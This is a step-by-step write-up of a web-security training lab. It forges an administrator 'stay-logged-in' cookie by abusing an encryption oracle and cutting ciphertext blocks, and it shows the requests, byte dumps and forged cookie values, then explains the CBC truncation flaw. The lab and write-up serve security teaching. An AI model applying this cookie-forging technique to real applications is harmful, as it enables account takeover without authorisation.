## Lab

**Authentication bypass via encryption oracle**

### Goal

- Exploit an encryption oracle to forge a valid `stay-logged-in` cookie.
    
- Gain access to the `/admin` panel.
    
- Delete the user `carlos`.
    

---

## Credentials

```text
wiener:peter
```

---

## 1. Understand the `stay-logged-in` cookie

After logging in with:

```text
username=wiener
password=peter
stay-logged-in=on
```

The application sets a cookie:

```http
Set-Cookie: stay-logged-in=<encrypted-value>
```

By placing this encrypted value in the `notification` cookie:

```http
GET /post?postId=2
Cookie: notification=<stay-logged-in-value>
```

the application decrypts it and displays:

```text
wiener:1788707384947
```

This reveals the plaintext structure:

```text
username:timestamp
```

Therefore, if we can create a ciphertext that decrypts to:

```text
administrator:<timestamp>
```

we can potentially forge the authentication cookie.

---

## 2. Identify the encryption oracle

The comment functionality encrypts user-controlled input.

Request:

```http
POST /post/comment
```

with an invalid email:

```http
email=test
```

The server returns an encrypted `notification` cookie.

The application later decrypts this cookie and displays the plaintext in the notification.

This gives us an **encryption/decryption oracle**:

```text
Our input
   ↓
Application encrypts it
   ↓
Encrypted notification cookie
   ↓
Application decrypts it
   ↓
Plaintext is displayed
```

---

## 3. Understand the plaintext

The application normally produces:

```text
Invalid email address: <email>
```

The important part is that the prefix:

```text
Invalid email address:
```

is **23 bytes**.

We want the decrypted plaintext to become:

```text
administrator:1788707384947
```

So we prepend 9 arbitrary characters:

```text
xxxxxxxxxadministrator:1788707384947
```

Now:

```text
23 + 9 = 32 bytes
```

AES uses a block size of:

```text
16 bytes
```

Therefore:

```text
32 bytes = 2 AES blocks
```

---

## 4. Generate the ciphertext

Send:

```http
POST /post/comment
```

with:

```text
email=xxxxxxxxxadministrator%3A1788707384947
```

The application returns an encrypted `notification` cookie.

After URL decoding and Base64 decoding, the ciphertext was:

```text
75 53 B4 C5 2E C6 7B CF 85 1E B4 B0 C7 07 6C EA
36 77 39 D0 DD 60 C2 A6 16 8A 82 19 BE 35 F2 D7
D5 E5 2C 2F 86 12 D1 C1 2A 27 24 4F 9D A3 35 9A
8B 4E 2C A2 2C BF FF AD B1 FC 16 8D 3A 6A 04 39
```

Split into AES blocks:

```text
Block 1:
75 53 B4 C5 2E C6 7B CF 85 1E B4 B0 C7 07 6C EA

Block 2:
36 77 39 D0 DD 60 C2 A6 16 8A 82 19 BE 35 F2 D7

Block 3:
D5 E5 2C 2F 86 12 D1 C1 2A 27 24 4F 9D A3 35 9A

Block 4:
8B 4E 2C A2 2C BF FF AD B1 FC 16 8D 3A 6A 04 39
```

---

## 5. Remove the first two blocks

The first two blocks correspond to the 32-byte prefix we don't want:

```text
xxxxxxxxx
```

combined with:

```text
Invalid email address:
```

The important idea is that the application accepts the remaining ciphertext and decrypts it using its own static IV.

So we remove:

```text
Block 1
Block 2
```

and keep:

```text
Block 3
Block 4
```

Remaining ciphertext:

```text
D5 E5 2C 2F 86 12 D1 C1 2A 27 24 4F 9D A3 35 9A
8B 4E 2C A2 2C BF FF AD B1 FC 16 8D 3A 6A 04 39
```

---

## 6. Encode the forged ciphertext

Base64 encode the remaining bytes:

```text
1eUsL4YS0cEqJyRPnaM1motOLKIsv/+tsfwWjTpqBDk=
```

URL encode it for use inside the cookie:

```text
1eUsL4YS0cEqJyRPnaM1motOLKIsv%2F%2BtsfwWjTpqBDk%3D
```

---

## 7. Verify the forged ciphertext

Send:

```http
GET /post?postId=2
Cookie: notification=1eUsL4YS0cEqJyRPnaM1motOLKIsv%2F%2BtsfwWjTpqBDk%3D
```

The application responds with:

```text
administrator:1788707384947
```

This confirms that we successfully forged a ciphertext that decrypts to an administrator identity.

---

## 8. Forge the authentication cookie

The application uses the same encrypted format for authentication:

```text
stay-logged-in=<encrypted username:timestamp>
```

Therefore, replace `notification` with `stay-logged-in`.

Remove the existing `session` cookie so that the application has to authenticate us using the forged persistent-login cookie.

Request:

```http
GET /admin HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: stay-logged-in=1eUsL4YS0cEqJyRPnaM1motOLKIsv%2F%2BtsfwWjTpqBDk%3D
```

The server decrypts:

```text
administrator:1788707384947
```

and authenticates us as:

```text
administrator
```

---

## 9. Access the admin panel

Navigate to:

```text
/admin
```

The admin panel is now accessible.

Delete:

```text
carlos
```

The lab is solved.

---

# Why does the attack work?

The vulnerability is caused by **improper use of encrypted user-controlled data**.

The application:

1. Encrypts attacker-controlled input.
    
2. Gives the ciphertext to the attacker.
    
3. Accepts attacker-controlled ciphertext again.
    
4. Decrypts it without properly validating the complete ciphertext structure.
    
5. Uses the decrypted value for authentication.
    

Because the encryption uses a block cipher such as AES, ciphertext is divided into fixed-size blocks:

```text
AES block size = 16 bytes
```

The application prepends a static IV during decryption. By removing the first two ciphertext blocks, we effectively cause the remaining ciphertext to be interpreted as the beginning of a new plaintext.

This allows us to transform:

```text
xxxxxxxxxadministrator:1788707384947
```

into:

```text
administrator:1788707384947
```

without knowing the encryption key.

---

# Attack flow

```text
Original plaintext:

Invalid email address:xxxxxxxxxadministrator:1788707384947
        │
        ▼
Application encrypts it
        │
        ▼
C1 | C2 | C3 | C4
        │
        │ remove C1 + C2
        ▼
C3 | C4
        │
        ▼
Application decrypts
        │
        ▼
administrator:1788707384947
```

Then:

```text
C3 | C4
  │
  ▼
stay-logged-in cookie
  │
  ▼
/admin
  │
  ▼
administrator access
```

---

# Key Takeaways

- Always investigate encrypted cookies that contain meaningful application data.
    
- Look for places where the same encrypted value is both **created and decrypted**.
    
- An encryption oracle can sometimes be abused without knowing the encryption key.
    
- Understand the cipher's block size.
    
- Look for predictable plaintext prefixes.
    
- Calculate exactly how many bytes/blocks need to be removed.
    
- **CBC ciphertext truncation** can be useful when the application accepts incomplete ciphertext and supplies the IV itself.
    
- Authentication should never rely solely on attacker-manipulable encrypted client-side data.
    

---

# Vulnerability Pattern

```text
Attacker-controlled plaintext
        ↓
Encryption oracle
        ↓
Attacker-controlled ciphertext
        ↓
Decryption oracle
        ↓
Authentication / authorization
        ↓
Account takeover
```

### Classification

- **Category:** Business Logic Vulnerability
    
- **Technique:** Encryption Oracle
    
- **Cryptography:** CBC / block cipher
    
- **Impact:** Authentication bypass
    
- **Privilege Escalation:** User → Administrator
    
- **Final Impact:** Unauthorized admin access